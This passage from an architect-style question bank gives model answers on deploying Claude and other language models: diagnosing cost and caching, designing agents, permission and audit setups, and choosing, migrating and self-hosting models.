> - **System prompt:** stable rules, role, format, and safety — same for every request.
> - **Retrieved context:** facts and documents relevant to this question — changes per request.
> - **Tool:** live data or actions (look up an order, create a ticket) — things that must be fetched or done at the time.
>
> Rule: rules go in the system prompt, knowledge comes from retrieval, and actions/live data go through tools.

### 2.3 Advanced / Scenario (Q161–Q190)

**Q161.** `[ANTH]` A customer's Claude costs are 5x their forecast. Diagnose it live, in order of what you'd check first.

<!-- answer -->
> **Answer:** Check in this order:
>
> 1. **Usage by model** — are requests going to a more expensive model than planned?
> 2. **Input tokens per request** — prompt bloat, long histories, big tool definitions or tool results.
> 3. **Prompt caching** — is it on and hitting (`cache_read_input_tokens`)?
> 4. **Output tokens and effort** — long answers or high effort where not needed.
> 5. **Request count** — retries, agent loops, duplicate calls.
> 6. **Batch-able work** sent as real-time requests.
>
> Then fix the biggest item first.

**Q162.** `[ANTH]` A customer says "Claude is worse than it was last month." Walk through your investigation.

<!-- answer -->
> **Answer:**
>
> - Ask for specific examples and the date it changed.
> - Check what changed on their side: prompts, data, model version/alias, settings, tools.
> - Run their old examples against the current setup and compare.
> - Check if they moved to a new model version that needs prompt changes (for example less prescriptive prompts, different effort defaults).
> - Build a small eval set to measure "worse" objectively, then fix prompts or settings.

**Q163.** `[ANTH]` Design a Claude-based contract analysis system for 50,000 documents with legal-grade traceability.

<!-- answer -->
> **Answer:**
>
> - Ingest 50,000 contracts; store each contract and clause with IDs, version, and page numbers.
> - Extract key fields with structured outputs (parties, dates, obligations, risky clauses).
> - Use **citations** so every finding points to exact text and pages.
> - Use the Batch API for the bulk processing; real-time API for questions.
> - Human review for high-risk findings.
> - Log model version, prompt version, and outputs for traceability.

**Q164.** Your agent loop occasionally runs 40 tool calls and burns the budget. Design the control mechanism.

<!-- answer -->
> **Answer:**
>
> - Set a hard maximum of tool calls per run (for example 20) and a cost/token budget (task budgets where supported).
> - Detect repeated identical calls and stop them.
> - Use lower effort for simple tasks (fewer, more consolidated tool calls).
> - Give better tools that do more per call.
> - When limits are hit, stop and return partial results.

**Q165.** A customer needs Claude to output data that always conforms to a 60-field schema. Architect the guarantee.

<!-- answer -->
> **Answer:**
>
> - Use **structured outputs** with the 60-field JSON schema (or a strict tool).
> - Validate in code against the schema and business rules.
> - For hard cases, split into smaller groups of fields.
> - If validation fails, retry with error feedback (limited), then route to human review.
> - Never pass invalid data downstream.

**Q166.** Prompt caching is enabled but hit rate is 12%. Debug the cause and propose fixes.

<!-- answer -->
> **Answer:** Common causes of a low cache hit rate:
>
> - Something changes at the start of the prompt (timestamps, user names, request IDs).
> - Tools are listed in different orders or change per request.
> - The cache breakpoint is in the wrong place or the prefix is too short to cache.
> - Traffic is too sparse, so the cache expires between requests.
> - Different models or settings break the prefix.
>
> Fixes: move all changing content after the cached part, sort tools consistently, place breakpoints correctly, keep a steady stream or pre-warm, and check `cache_read_input_tokens`.

**Q167.** Design a Claude deployment for a healthcare customer with HIPAA and no-retention requirements.

<!-- answer -->
> **Answer:**
>
> - Use a HIPAA-eligible setup with a signed **BAA** (first-party API or a cloud platform like Bedrock/Vertex under their BAA).
> - Use only features and models covered by that agreement and zero-data-retention settings (check eligibility — some features and models are not covered).
> - Minimize PHI sent; encrypt data; keep your own logs secure and access-controlled.
> - Private networking where available.

**Q168.** A customer wants Claude to act on their behalf in 6 SaaS systems. Design the permission and audit model.

<!-- answer -->
> **Answer:**
>
> - Each SaaS system uses the **user's own OAuth token** with minimum scopes.
> - Tools check permissions; risky actions need user confirmation.
> - Tokens stored encrypted; short-lived; easy to revoke.
> - Every action logged: user, system, action, data, result, time.
> - Users can view connections and actions taken.

**Q169.** Streaming responses intermittently truncate for 3% of users. Walk through root-cause analysis.

<!-- answer -->
> **Answer:**
>
> - Check `stop_reason` in failing cases: is it `max_tokens` (limit too low)?
> - Check timeouts: proxies, load balancers, or client timeouts cutting long streams.
> - Check network drops for mobile users; add reconnect logic.
> - Check for errors mid-stream (`error` events, overloaded responses) that are not handled.
> - Compare affected users by region, client version, and response length.

**Q170.** Design a multi-agent Claude system with a lead agent and four specialists. Define the contracts between them.

<!-- answer -->
> **Answer:**
>
> - **Lead agent:** plans, assigns tasks, and combines results.
> - **Four specialists** (for example research, data analysis, writing, review), each with its own tools and instructions.
> - **Contracts:** each task message has a task ID, goal, inputs, expected output schema, limits (time/tokens), and allowed tools. Each result has status, structured output, sources, and errors.
> - Specialists cannot call each other directly; only the lead coordinates.

**Q171.** A customer compares Claude against another model with a badly designed eval. Redesign the evaluation.

<!-- answer -->
> **Answer:** A good evaluation:
>
> - Uses the customer's **real tasks** and data.
> - Uses the **same prompts style adjusted fairly** for each model (or each model's best prompt).
> - Has enough examples (hundreds), with clear scoring rules.
> - Uses blind scoring (judges don't know which model).
> - Measures quality, latency, and cost together.
> - Is repeated to account for randomness.

**Q172.** Design the architecture for a Claude-powered assistant embedded in a Salesforce Lightning page.

<!-- answer -->
> **Answer:**
>
> - A Lightning Web Component in the Salesforce page.
> - It calls an Apex controller, which calls a backend service (or uses a Named Credential to call your API).
> - The backend calls Claude with record context, fetched with the user's permissions.
> - Return the answer to the component; actions go through Salesforce APIs with confirmation.
> - Respect Salesforce permissions and log usage.

**Q173.** Extended thinking improves accuracy 8% but triples latency. Present the trade-off decision to the business.

<!-- answer -->
> **Answer:**
>
> - Show the numbers: +8% accuracy, 3× latency, and the cost change.
> - Show what an error costs the business vs. what waiting costs.
> - Options: use higher effort only for high-value or hard requests; keep fast mode for simple ones.
> - Recommend the option with the best value, and test it with users.

**Q174.** Design a Claude integration for a customer whose data must never leave their VPC.

<!-- answer -->
> **Answer:**
>
> - Use Claude through the customer's cloud: **Bedrock** (AWS) or **Vertex AI** (Google Cloud) or Foundry (Azure), with **private endpoints** so traffic stays on the private network.
> - Keep data stores, retrieval, and logs inside the VPC.
> - Note: the model runs in the cloud provider's service, not inside the customer's VPC — confirm that this meets their requirement.

**Q175.** Your Claude-based agent has a 4% rate of taking a wrong action. Design the containment architecture.

<!-- answer -->
> **Answer:**
>
> - Require approval for risky actions.
> - Validate every action in code (rules, limits).
> - Use dry-run/preview before execution.
> - Limit permissions and the number of changes.
> - Make actions reversible and keep undo logs.
> - Monitor for unusual actions and stop the agent automatically.

**Q176.** A prompt works in testing and fails in production 20% of the time. List the likely causes in priority order.

<!-- answer -->
> **Answer:** Most likely causes, in order:
>
> 1. **Inputs differ** — real data is longer, messier, or different from test data.
> 2. **Context differences** — production adds history, documents, or tools that confuse the model.
> 3. **Limits** — `max_tokens` too low, timeouts, rate limits.
> 4. **Different model or settings** in production.
> 5. **Bugs** in prompt assembly (missing variables, wrong order).
> 6. Test set too small or too easy.

**Q177.** Design a system that uses Claude to generate code, run it, and self-correct, with safety boundaries.

<!-- answer -->
> **Answer:**
>
> - Claude writes code → code runs in an **isolated sandbox** (no network, no secrets, CPU/memory/time limits) — for example the code execution tool.
> - Errors and test results go back to Claude to fix.
> - Limit the number of attempts.
> - Code that will be used in real systems needs tests and human review.
> - Never run generated code with production access.

**Q178.** Migrate a 3,000-line monolithic prompt into a maintainable structure. What is your method?

<!-- answer -->
> **Answer:**
>
> 1. Read and list all instructions; group them by purpose.
> 2. Remove duplicates, outdated rules, and things the model does by default.
> 3. Split into modules: core rules, task-specific sections, examples, and formats.
> 4. Store modules separately; build the final prompt from them.
> 5. Test each change with an eval set to keep behavior the same.

**Q179.** Design a Claude-based system that must handle 12 languages with consistent quality.

<!-- answer -->
> **Answer:**
>
> - Write the system prompt in one language; tell Claude to answer in the user's language.
> - Use multilingual retrieval.
> - Build an eval set for each of the 12 languages.
> - Have native speakers review samples.
> - Track quality per language and fix the weakest.

**Q180.** A customer is hitting rate limits at peak. Design the queuing and backpressure architecture.

<!-- answer -->
> **Answer:**
>
> - Put requests in a queue in front of Claude.
> - Workers send requests at a rate that matches the limits (token bucket).
> - Prioritize interactive traffic; delay batch work (or move it to the Batch API).
> - When the queue is too long, return "busy, try again" quickly.
> - Request higher limits and use caching to reduce token usage.

**Q181.** Design an approach to A/B test two Claude system prompts in production with real users.

<!-- answer -->
> **Answer:**
>
> - Randomly assign users to prompt A or B (sticky per user).
> - Log the prompt version with every request.
> - Choose a main metric (resolution rate, thumbs up).
> - Calculate sample size; run until reached.
> - Compare with statistical tests; check safety metrics too.

**Q182.** A regulator asks how you prevent the assistant from giving financial advice. Show your architecture.

<!-- answer -->
> **Answer:**
>
> - The system prompt defines what the assistant may and may not say.
> - An output classifier checks for personal investment recommendations and blocks them.
> - Approved content and templates for financial information.
> - Questions asking for advice are routed to licensed advisors.
> - All conversations logged and reviewed by compliance.

**Q183.** Design a Claude-powered triage system for 20,000 daily support tickets with human escalation.

<!-- answer -->
> **Answer:**
>
> - Claude (a fast, cheap tier) classifies each ticket: category, priority, sentiment, and suggested team.
> - Use structured output.
> - High-confidence, low-risk tickets are routed automatically; others go to humans.
> - Use the Batch API for non-urgent backlogs.
> - Measure accuracy and improve with feedback.

**Q184.** Your tool-use success rate is 91% and the business needs 99%. Where do you look and in what order?

<!-- answer -->
> **Answer:** Look in this order:
>
> 1. **Tool descriptions** — are they clear? When to use, when not?
> 2. **Too many or similar tools** — reduce and rename.
> 3. **Input schemas** — use `strict: true` and clear parameter descriptions.
> 4. **Error handling** — return clear error messages so Claude can recover.
> 5. **Context** — does Claude have the info it needs?
> 6. **Model and effort** — try a stronger model or higher effort.
> 7. Add human approval or fallbacks for the remaining failures.

**Q185.** Design the observability stack for a Claude application: what do you log, trace, and alert on?

<!-- answer -->
> **Answer:**
>
> - **Log:** request ID, model, prompt version, tokens (including cache reads), cost, latency, stop reason, tool calls, errors.
> - **Trace:** each step (retrieval, model call, tools) with OpenTelemetry.
> - **Alert on:** error rates, 429/529 spikes, latency, cost spikes, refusal-rate changes, quality score drops.
> - Dashboards for usage, cost, and quality.

**Q186.** A customer wants to fine-tune. Talk them through whether they should, and what you'd do instead.

<!-- answer -->
> **Answer:** Ask: what problem are you trying to fix?
>
> - Facts or company knowledge → use **RAG**, not fine-tuning.
> - Format or style → try better prompts, examples, and structured outputs.
> - Cost or speed → try a smaller model, caching, and lower effort.
>
> Fine-tuning costs time and money, needs data, and must be redone for new models. Try these cheaper options first and measure.

**Q187.** Design a Claude architecture for a workload that mixes real-time chat and nightly batch processing.

<!-- answer -->
> **Answer:**
>
> - **Real-time chat:** streaming Messages API, fast model, prompt caching.
> - **Nightly batch:** Message Batches API (about half price).
> - Share prompts, tools, and evaluation between both.
> - Separate rate-limit budgets so batch work never slows chat.

**Q188.** Present the technical differentiation of Claude to a CTO who is currently standardized on another provider.

<!-- answer -->
> **Answer:** Focus on the CTO's needs:
>
> - Show results on **their own tasks** (a quick eval).
> - Strengths: strong coding and agentic work, long context, tool use, safety, and enterprise features (caching, batch, citations, structured outputs).
> - Available through their cloud (Bedrock, Vertex, Foundry) — easy procurement and security.
> - Suggest a low-risk pilot alongside the current provider using a gateway, so switching costs stay low.

**Q189.** Design a Claude-based agent that operates on a customer's file system with least-privilege guarantees.

<!-- answer -->
> **Answer:**
>
> - Give the agent access only to one specific folder (sandbox or container).
> - Read-only by default; write access only where needed.
> - No access to secrets, system files, or the network unless required.
> - Require approval for deletes or overwrites.
> - Log every file action; keep backups.
>
> (The Agent SDK and Claude Code have built-in permission settings to help with this.)

**Q190.** Build the 90-day plan to take a Claude proof-of-concept to production at enterprise scale.

<!-- answer -->
> **Answer:**
>
> - **Days 1–30:** set production goals and metrics; build an eval set; security and legal review; choose the platform (API, Bedrock, or Vertex).
> - **Days 31–60:** production architecture (gateway, logging, guardrails, caching), integrations, load testing, pilot with real users.
> - **Days 61–90:** fix issues, monitoring and alerts, runbooks, cost controls, gradual rollout to all users, and handover to the operations team.

---

[↑ Back to contents](#contents)

<a id="section-3"></a>

## Section 3 — GPT, Multi-Model & Model Selection (Q191–Q260)

### 3.1 Foundational (Q191–Q215)

**Q191.** What are the practical differences between the major frontier model families for enterprise work?

<!-- answer -->
> **Answer:** The big families (Anthropic Claude, OpenAI GPT, Google Gemini, Meta Llama, Mistral, and others) differ in:
>
> - **Quality by task:** some are stronger at coding, others at multimodal or long documents.
> - **Context window and output limits.**
> - **Features:** tool use, structured outputs, caching, citations, batch APIs.
> - **Where you can run them:** their own API, cloud platforms (Bedrock, Vertex, Azure), or self-hosted (open-weight models).
> - **Price, speed, and rate limits.**
> - **Enterprise terms:** data retention, certifications, regions.
>
> Always test on your own tasks; rankings change often.

**Q192.** Explain the difference between a base model, an instruct model, and a reasoning model.

<!-- answer -->
> **Answer:**
>
> - **Base model:** trained only to predict the next word on lots of text. It continues text but does not follow instructions well.
> - **Instruct (chat) model:** a base model further trained to follow instructions and chat safely. Most apps use this.
> - **Reasoning model:** an instruct model trained to "think" step by step before answering. Better at hard math, logic, and planning, but slower and uses more tokens.

**Q193.** What is the difference between open-weight and open-source models?

<!-- answer -->
> **Answer:**
>
> - **Open-weight:** the trained model files (weights) are published, so you can download and run them. But the training data and code may be private, and the license may have limits.
> - **Open-source:** everything needed to rebuild and change it — weights, code, and often data — under an open license that allows free use and changes.
>
> Many "open" models are open-weight, not fully open-source. Read the license.

**Q194.** Explain how tokenization differences between providers affect cost comparisons.

<!-- answer -->
> **Answer:** Each provider splits text into tokens differently. The same text might be 1,000 tokens for one model and 1,300 for another. So a lower **price per token** does not always mean a lower **price per task**.
>
> Compare fairly: run the same real requests through each model and compare **total cost per request** (input + output tokens × price), not the price list alone.

**Q195.** What is the difference between structured outputs and function calling in the OpenAI API?

<!-- answer -->
> **Answer:**
>
> - **Function calling (tools):** the model chooses to call a function and returns arguments for it; your code runs the function. Used for actions and fetching data.
> - **Structured outputs:** the model's answer itself is forced to match a JSON schema. Used when you just want data back in a fixed format.
>
> Function calling can also use strict schemas, but its purpose is calling tools; structured outputs is about the shape of the final answer.

**Q196.** How do embeddings models differ from chat models architecturally?

<!-- answer -->
> **Answer:**
>
> - **Embedding models** read text and output **one list of numbers** (a vector) that represents meaning. They do not write text. Used for search and similarity.
> - **Chat models** read text and **generate new text**, token by token.
>
> Embedding models are smaller, faster, cheaper, and run once per document or query.

**Q197.** What is a mixture-of-experts model and why does it matter for cost?

<!-- answer -->
> **Answer:** A **mixture-of-experts (MoE)** model has many "expert" sub-networks, but only a few are used for each token. So it has the knowledge of a large model but only pays the compute cost of a smaller one per token.
>
> For cost: cheaper and faster per token than a dense model of the same size. But it still needs lots of memory to hold all experts, which matters if you self-host.

**Q198.** Explain context window vs. effective context — why do they differ?

<!-- answer -->
> **Answer:**
>
> - **Context window:** the maximum tokens the model can accept.
> - **Effective context:** how much of that it can actually use well.
>
> They differ because models can miss details in very long inputs ("lost in the middle"), and quality can drop as context grows. Test with your own long documents to see how much context works reliably.

**Q199.** What is model distillation and when is it the right enterprise answer?

<!-- answer -->
> **Answer:** **Distillation:** train a small "student" model to copy a large "teacher" model's outputs.
>
> It's the right answer when you have a **high-volume, narrow, stable task** (like classifying tickets) where the big model works well but costs too much or is too slow. The small model becomes cheap and fast for that one task. It is not good for broad, changing tasks.

**Q200.** Define quantization and its trade-offs for self-hosted models.

<!-- answer -->
> **Answer:** **Quantization** stores model numbers with fewer bits (for example 16-bit → 8-bit or 4-bit).
>
> - **Pros:** much less GPU memory, faster, cheaper hardware.
> - **Cons:** some quality loss, especially at very low bits; must be tested.
>
> Common choice: 8-bit for little loss; 4-bit when memory is very tight.

**Q201.** What is the difference between LoRA fine-tuning and full fine-tuning?

<!-- answer -->
> **Answer:**
>
> - **Full fine-tuning:** updates all of the model's weights. Most flexible but needs lots of GPU memory, time, and a full copy of the model for each version.
> - **LoRA:** adds small extra "adapter" layers and trains only those. Much cheaper and faster, tiny files, and you can swap adapters for different tasks on one base model.
>
> LoRA is the usual choice for enterprises.

**Q202.** Explain what a model card is and what an architect should extract from one.

<!-- answer -->
> **Answer:** A model card is a document describing a model. Extract:
>
> - What it is good and bad at; intended uses.
> - Context window, languages, and modalities.
> - Evaluation results and known limitations.
> - Safety testing and risks.
> - Training data overview and cutoff date.
> - License and usage restrictions.

**Q203.** What are the main serving frameworks for open-weight models?

<!-- answer -->
> **Answer:** Popular serving frameworks:
>
> - **vLLM:** fast, widely used, efficient memory (PagedAttention).
> - **Hugging Face TGI (Text Generation Inference).**
> - **NVIDIA TensorRT-LLM / Triton:** very fast on NVIDIA GPUs.
> - **SGLang:** fast serving with structured generation features.
> - **Ollama / llama.cpp:** simple local and CPU/edge use.

**Q204.** What is speculative decoding and what problem does it solve?

<!-- answer -->
> **Answer:** **Speculative decoding:** a small, fast "draft" model guesses several next tokens; the big model checks them all at once and keeps the correct ones.
>
> It solves **slow generation**: the big model produces text faster with the same quality, because it verifies many tokens in one step instead of generating one by one.

**Q205.** Explain the difference between latency, time-to-first-token, and tokens-per-second.

<!-- answer -->
> **Answer:**
>
> - **Time to first token (TTFT):** how long until the first word appears.
> - **Tokens per second:** how fast the text streams after that.
> - **Latency (total):** time until the whole answer is finished.
>
> For chat, TTFT matters most for how fast it "feels." For long outputs, tokens per second matters too.

**Q206.** What is a router model and where does it sit in an architecture?

<!-- answer -->
> **Answer:** A **router model** is a small, fast model (or classifier) that looks at each request and decides which model or path should handle it (cheap vs. powerful, or which specialist).
>
> It sits **in the gateway or orchestration layer**, before the main model call.

**Q207.** Define benchmark contamination and why it affects your model selection.

<!-- answer -->
> **Answer:** **Benchmark contamination** means test questions from a public benchmark ended up in the model's training data. The model may have "memorized" answers, so its score looks better than its real ability.
>
> That's why you should not choose models only by public benchmarks — test on your own private tasks.

**Q208.** What is the difference between a provider SLA and a model quality guarantee?

<!-- answer -->
> **Answer:**
>
> - **Provider SLA:** a promise about **availability** (uptime, maybe latency), with credits if they miss it.
> - **Model quality guarantee:** a promise about how **good** the answers are — providers almost never give this.
>
> So you must measure and monitor quality yourself.

**Q209.** Explain multimodal capability differences and when they matter architecturally.

<!-- answer -->
> **Answer:** Models differ in what inputs they accept (images, PDFs, audio, video) and how well they understand them (charts, handwriting, tables).
>
> It matters architecturally when your use case depends on it: you may need file upload and storage, conversion steps (PDF to images), more tokens and cost, and different models for different file types.

**Q210.** What is an embedding dimension and how does it affect vector DB cost?

<!-- answer -->
> **Answer:** The **embedding dimension** is the number of values in each vector (for example 384, 1024, 3072).
>
> Storage ≈ number of vectors × dimension × 4 bytes. Bigger dimensions mean more memory, bigger and more expensive vector DB nodes, and slower search. Choose the smallest dimension that keeps search quality high, or use quantization.

**Q211.** What is the role of a reranker model?

<!-- answer -->
> **Answer:** A **reranker** takes the top search results (for example 50) and re-scores each one by reading it together with the question. It is more accurate than the first search, so the best results move to the top.
>
> It sits between retrieval and the LLM to make sure the LLM gets the most relevant chunks.

**Q212.** Explain the difference between a small language model and a frontier model in deployment terms.

<!-- answer -->
> **Answer:**
>
> - **Small language model (SLM):** fits on one GPU, a CPU, or even a phone. Cheap, fast, can run on-prem or offline. Good for narrow tasks.
> - **Frontier model:** very large, usually accessed via API or many GPUs. Best quality on hard tasks, higher cost and latency.
>
> Use SLMs for simple, high-volume, private, or edge work; frontier models for complex reasoning.

**Q213.** What does "model provider abstraction layer" mean and what does it typically get wrong?

<!-- answer -->
> **Answer:** It is a layer that lets apps call many model providers through one interface.
>
> What it often gets wrong:
>
> - Hides useful provider-specific features (caching, thinking, citations).
> - Assumes prompts work the same on every model.
> - Treats tokens and limits as the same everywhere.
> - Weak error handling for different error types.
>
> Fix: common basics plus "escape hatches" for special features, and test per model.

**Q214.** What is a model gateway and how does it differ from an API gateway?

<!-- answer -->
> **Answer:**
>
> - **API gateway:** general front door for APIs — auth, routing, rate limits by requests.
> - **Model gateway (AI gateway):** built for AI traffic — routes to model providers, counts **tokens** and costs, handles streaming, prompt logging, PII redaction, model fallback, and caching.
>
> They often work together: API gateway in front, model gateway behind.

**Q215.** Explain provisioned throughput vs. on-demand inference.

<!-- answer -->
> **Answer:**
>
> - **On-demand:** pay per token; easy to start; but shared capacity can mean rate limits and variable latency.
> - **Provisioned throughput:** reserve dedicated capacity for a fixed price (often monthly). Predictable performance; cheaper at steady high volume; wasted if unused.
>
> Use provisioned for steady baseline traffic and on-demand for spikes.

### 3.2 Intermediate & Scenario (Q216–Q260)

**Q216.** Design a model selection framework you'd hand to 20 application teams.

<!-- answer -->
> **Answer:** Give teams a simple step-by-step framework:
>
> 1. **Must-haves:** data rules, region, compliance → filter allowed models.
> 2. **Task type:** simple / normal / complex → starting tier.
> 3. **Test:** run the team's eval set on 2–3 approved models.
> 4. **Score:** quality, latency, cost per task.
> 5. **Pick** the cheapest model that meets the quality bar.
> 6. **Re-check** every 6 months or when new models arrive.
>
> Provide the eval tooling and an approved model list.

**Q217.** How do you compare two models fairly when they have different tokenizers and pricing units?

<!-- answer -->
> **Answer:**
>
> - Use the **same real requests** for both.
> - Measure **actual tokens used** (from each API's usage data) and multiply by each price — this gives **cost per request**.
> - Measure **quality** on the same eval set.
> - Compare **cost per successful task**, not price per token.
> - Include latency and any extra costs (caching, batch discounts).

**Q218.** Design a multi-model routing strategy based on task complexity.

<!-- answer -->
> **Answer:**
>
> - A fast classifier rates each request's difficulty (simple, medium, complex).
> - Simple → small cheap model; medium → mid model; complex → top model.
> - If a cheap model's answer fails checks (format, confidence), escalate to a stronger model.
> - Track quality and cost per route and adjust thresholds.

**Q219.** When is self-hosting an open-weight model genuinely cheaper than an API? Show the math.

<!-- answer -->
> **Answer:**
>
> - **API cost/month** = tokens per month × price per token.
> - **Self-host cost/month** = GPU servers running 24/7 + engineers + monitoring + power/hosting.
>
> Example: GPUs + people = $50,000/month. API price = $2 per million tokens. Break-even = 50,000 ÷ 2 = **25 billion tokens/month**. Below that, the API is cheaper. Self-hosting only wins with high, steady volume, good GPU usage, and acceptable model quality.

**Q220.** How do you architect an abstraction layer that doesn't reduce every model to the lowest common denominator?

<!-- answer -->
> **Answer:**
>
> - Define a common core (messages, tools, streaming, usage).
> - Allow **provider-specific options** to pass through (for example caching hints, thinking settings, citations).
> - Expose a **capabilities list** per model so apps know what is supported.
> - Allow model-specific prompt templates.
> - Test every feature per provider.

**Q221.** A team wants to use five different models across five features. Argue for or against consolidation.

<!-- answer -->
> **Answer:** **For consolidation:** fewer prompts and integrations to maintain, simpler evals, better volume discounts, easier security reviews.
>
> **Against:** each feature may really need a different strength (cheap and fast vs. powerful).
>
> Recommendation: consolidate to 2–3 models (for example one cheap, one strong) unless tests show a clear benefit from more.

**Q222.** Design a migration plan from one model provider to another for 30 production prompts.

<!-- answer -->
> **Answer:**
>
> 1. Inventory all 30 prompts with owners and eval sets.
> 2. Build or update eval sets for each.
> 3. Run them on the new provider; adapt prompts as needed.
> 4. Shadow-test with production traffic.
> 5. Canary release prompt by prompt (low risk first).
> 6. Keep the old provider available for rollback until stable.

**Q223.** How do you handle the fact that prompts are not portable across model families?

<!-- answer -->
> **Answer:**
>
> - Keep a model-specific version of each important prompt.
> - Store the **intent** (task, rules, examples) separately from the model-specific wording.
> - Test every prompt on every model you plan to use.
> - Use structured outputs and tools to reduce format differences.

**Q224.** Design an evaluation harness that scores candidate models on your actual workload, not benchmarks.

<!-- answer -->
> **Answer:**
>
> - Collect real tasks from your app (anonymized), with correct answers or scoring rubrics.
> - Use the same prompts, tools, and context as production.
> - Score with automatic checks and validated LLM judges.
> - Measure quality, cost, and latency.
> - Run every candidate model through the same harness and compare.

**Q225.** What is your approach to shadow-testing a new model against production traffic?

<!-- answer -->
> **Answer:**
>
> - Copy a sample of real requests to the new model in the background.
> - Users only see the current model's answers.
> - Compare outputs with judges and metrics.
> - No side effects (no tool writes) from the shadow model.
> - Review differences, then decide on a canary release.

**Q226.** How do you decide when a smaller model plus retrieval beats a larger model alone?

<!-- answer -->
> **Answer:**
>
> - Test both on your eval set: small model + RAG vs. large model alone (and large model + RAG).
> - A small model + RAG often wins on **factual company questions**, where the facts come from documents, not the model's memory.
> - A large model wins when the task needs deep **reasoning**.
> - Compare cost and latency too.

**Q227.** Design a cost/quality/latency scoring model for choosing among six candidate models.

<!-- answer -->
> **Answer:**
>
> - Give each model a score per dimension: quality (eval score), cost (per task), latency (p95).
> - Normalize each to 0–1.
> - Weighted total, for example quality 50%, cost 30%, latency 20% (weights chosen by the business).
> - First remove models that fail hard requirements (compliance, minimum quality).
> - Pick the top score.

**Q228.** How would you handle a provider price change that breaks your unit economics?

<!-- answer -->
> **Answer:**
>
> - Measure the new cost per task.
> - Short term: caching, shorter prompts, smaller models for easy requests.
> - Evaluate other providers or models (thanks to the gateway, switching is easier).
> - Negotiate with the provider (commitments for discounts).
> - Adjust pricing for your own product if needed.

**Q229.** Design an architecture that uses a cheap model to triage and an expensive model to resolve.

<!-- answer -->
> **Answer:**
>
> - Every request goes first to a **cheap model** that classifies or tries to answer.
> - If it is simple and confident → done.
> - If it is complex or low confidence → send to the **expensive model**.
> - Track how many escalate and the quality of both paths.

**Q230.** What is your approach to multi-provider redundancy without doubling maintenance cost?

<!-- answer -->
> **Answer:**
>
> - Use one gateway with adapters for both providers.
> - Keep prompts portable, and test on the backup provider in CI automatically.
> - Send a small share of real traffic to the backup to keep it "warm" and tested.
> - Share eval sets and monitoring.

**Q231.** How do you evaluate whether reasoning models are worth their latency for a given use case?

<!-- answer -->
> **Answer:**
>
> - Test on your use case: accuracy with and without reasoning.
> - Measure latency and cost difference.
> - Ask: is the accuracy gain worth the wait and cost for this use case?
> - Often: use reasoning for hard, high-value tasks; skip it for simple, interactive ones.

**Q232.** Design a strategy for using open-weight models for PII-sensitive steps and hosted APIs elsewhere.

<!-- answer -->
> **Answer:**
>
> - Steps that see PII (extract, redact, classify) run on a **self-hosted open-weight model** inside your network.
> - Data with PII removed goes to hosted APIs for harder reasoning.
> - The gateway enforces the routing based on data labels.
> - Log what went where.

**Q233.** How do you convince a team that their fine-tuning project should be a RAG project?

<!-- answer -->
> **Answer:**
>
> - Ask what they want to fix. If it's **facts or knowledge**, fine-tuning is a poor fit (facts change, hard to update, no citations).
> - Show a quick RAG prototype on their data with an eval comparison.
> - Explain RAG costs, update speed, and traceability benefits.
> - Keep fine-tuning as an option for style or format later.

**Q234.** Design the GPU capacity plan for a self-hosted model serving 500 concurrent users.

<!-- answer -->
> **Answer:**
>
> - Estimate tokens per user per second and average context length.
> - Check how many concurrent requests one GPU (or GPU group) can serve for your model size (load test with vLLM or similar).
> - Number of GPUs = 500 ÷ users per GPU group, plus 20–30% headroom and extra for failover.
> - Consider quantization to fit more users per GPU.

**Q235.** `[AWS]` Design a Bedrock-based multi-model architecture with cross-region failover.

<!-- answer -->
> **Answer:**
>
> - Use Bedrock in two or more regions, with **cross-region inference profiles** where allowed.
> - A gateway (or Lambda) routes to different models by task.
> - On errors or throttling, fail over to another region or model.
> - Use VPC endpoints, IAM roles, and CloudWatch monitoring.
> - Respect data residency rules when choosing regions.

**Q236.** `[GOOG]` Design a Vertex AI architecture that mixes first-party and third-party models.

<!-- answer -->
> **Answer:**
>
> - Use Vertex AI's **Model Garden**: Google's Gemini models plus third-party models (like Claude) through one platform.
> - One gateway layer routes by task.
> - Same IAM, VPC Service Controls, and logging for all.
> - Evaluate each model with the same tools.

**Q237.** `[MSFT]` Design an Azure OpenAI deployment across three regions with quota management.

<!-- answer -->
> **Answer:**
>
> - Deploy Azure OpenAI resources in three regions.
> - Use Azure API Management (or a gateway) to load-balance and fail over.
> - Track quotas (tokens per minute) per deployment; use PTUs for steady load, pay-as-you-go for spikes.
> - Per-team quotas at the gateway.
> - Private endpoints and monitoring.

**Q238.** `[OAI]` A customer wants to migrate 200 prompts from another provider. Design the process and the eval gates.

<!-- answer -->
> **Answer:**
>
> 1. Inventory the 200 prompts and group by type.
> 2. Build eval sets for each (or each group).
> 3. Translate prompts to the new model's style.
> 4. Run evals; fix failures.
> 5. Eval gate: each prompt must reach the old quality (or better).
> 6. Shadow and canary releases; rollback plan.

**Q239.** How do you handle a model upgrade that improves benchmarks but regresses your specific use case?

<!-- answer -->
> **Answer:**
>
> - Do not upgrade that use case yet; keep the old model pinned for it.
> - Study the failures and adjust the prompt for the new model.
> - Re-test; upgrade only when your eval passes.
> - Report the regression to the provider.

**Q240.** Design an architecture that lets you swap the model behind a feature with zero application changes.

<!-- answer -->
> **Answer:**
>
> - All apps call a **gateway** using a **logical model name** (for example "summarizer-default").
> - The gateway maps the name to the real model in config.
> - Prompts are stored per model in a registry.
> - Changing the model = changing config, after tests pass.

**Q241.** A team reports that a newer, better model produces worse results. Diagnose.

<!-- answer -->
> **Answer:**
>
> - Check if the prompt was written for the old model (too forceful or detailed instructions).
> - Check changed parameters, defaults, or removed features.
> - Check if output formats changed and broke parsing.
> - Check test data and examples.
> - Adjust the prompt for the new model and re-test.

**Q242.** Design the deprecation runbook for a model your platform will retire in 90 days.

<!-- answer -->
> **Answer:**
>
> 1. Find all users of the model (gateway logs).
> 2. Announce the retirement date and the replacement.
> 3. Provide eval tools and migration guides.
> 4. Track progress per team.
> 5. Reminders at 60, 30, 7 days.
> 6. Block the old model on the date (with exceptions only by approval).

**Q243.** How would you architect for a future where models get 10x cheaper every 18 months?

<!-- answer -->
> **Answer:**
>
> - Do not lock in long expensive contracts.
> - Build a model-agnostic gateway so switching is easy.
> - Design features that become affordable later (for example more AI calls per task).
> - Re-check build vs. buy decisions often.
> - Invest in your data and evaluations, which stay valuable.

**Q244.** Design a hybrid architecture: frontier model for reasoning, fine-tuned small model for extraction.

<!-- answer -->
> **Answer:**
>
> - The **frontier model** plans and reasons (for example decides what to do with a document).
> - A **fine-tuned small model** does high-volume extraction quickly and cheaply.
> - An orchestrator connects them.
> - Validate the small model's output; escalate failures to the frontier model.

**Q245.** What is your framework for deciding fine-tune vs. RAG vs. prompt vs. tool?

<!-- answer -->
> **Answer:**
>
> - Needs **live data or actions** → **tool**.
